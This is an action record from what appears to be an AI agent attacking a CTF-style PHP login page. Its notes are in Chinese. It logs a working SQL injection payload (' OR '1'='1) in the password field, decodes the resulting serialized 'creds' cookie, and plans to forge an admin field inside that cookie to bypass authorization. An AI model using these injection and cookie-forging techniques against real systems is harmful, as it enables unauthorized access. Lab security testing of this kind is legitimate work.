# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 密码字段SQLi确认302，与username同族，记录证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"## 密码字段SQL注入验证结果\n\n- POST username=admin\u0026password=' OR '1'='1 → HTTP 302 Found，Set-Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjExOiInIE9SICcxJz0nMSI7fQ==\n- 解码: a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";s:11:\"' OR '1'='1\";}\n- 携带该cookie GET /index.php → 200, 显示 \"User: admin \u003cbr\u003eOh Sorry but...you are not the admin :(\" （与直接伪造username=admin的cookie结果一致）\n- 确认：password字段存在SQL注入（与username字段同模式），提交后均返回302+creds cookie\n- 关键阻塞：无论cookie中username还是password填什么值，只要username=admin就显示\"User: admin\"但拒绝为admin，说明admin判定逻辑不依赖cookie中username/password的字面值比较，可能涉及数据库二次查询或序列化数组需额外字段","human_readable_thought":"密码字段SQLi确认302，与username同族，记录证据后收口","identifier":"password_sqli_evidence","next_movements":[{"content":"尝试在creds cookie序列化数组中添加admin布尔字段绕过第二层检查","id":"try_serialize_admin_field","op":"add"}],"server_name":""}
```

